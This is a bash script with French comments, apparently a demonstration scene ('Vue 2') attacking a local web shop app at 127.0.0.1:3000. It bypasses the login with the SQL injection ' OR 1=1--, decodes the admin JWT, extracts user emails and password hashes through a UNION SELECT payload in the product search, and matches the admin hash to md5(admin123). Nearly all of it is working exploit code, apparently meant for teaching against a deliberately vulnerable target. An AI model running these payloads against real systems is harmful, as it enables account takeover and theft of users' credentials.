#!/bin/bash
# Vue 2 — injection SQL : contournement du login puis extraction de la base.
set -uo pipefail
printf '\033[?25l'
echo
echo
B=http://127.0.0.1:3000

echo '--- 1. Contournement de l’authentification ---'
jq -n --arg e "' OR 1=1--" --arg p x '{email:$e,password:$p}' > /tmp/login.json
TOKEN=$(curl -s -H 'Content-Type: application/json' --data @/tmp/login.json \
    "$B/rest/user/login" | jq -r '.authentication.token')
printf '  email envoyé : %s\n' "' OR 1=1--"
printf '  réponse      : HTTP 200 · JWT de %s caractères\n' "${#TOKEN}"
python3 - "$TOKEN" <<'PY'
import base64, json, sys
s = sys.argv[1].split('.')[1]
s += '=' * (-len(s) % 4)
d = json.loads(base64.urlsafe_b64decode(s))['data']
print(f"  jeton décodé : rôle {d['role']} · {d['email']}")
PY

echo
echo '--- 2. Extraction par UNION dans la recherche ---'
Q="a')) UNION SELECT id,email,password,4,5,6,7,8,9,10 FROM Users--"
curl -s -G --data-urlencode "q=$Q" "$B/rest/products/search" > /tmp/union.json
printf '  charge utile : %s…\n' "${Q:0:56}"
printf '  lignes       : %s comptes extraits\n' "$(jq '.data | length' /tmp/union.json)"
jq -r '.data[:3][] | "  \(.name) · \(.description[0:12])…"' /tmp/union.json

echo
echo '--- 3. Empreinte vérifiée hors ligne ---'
printf '  md5(admin123) : %s…\n' "$(printf admin123 | md5sum | cut -c1-12)"
printf '  hash admin    : %s…\n' \
    "$(jq -r '.data[0].description' /tmp/union.json | cut -c1-12)"
echo '  → mot de passe administrateur retrouvé, sans force brute.'
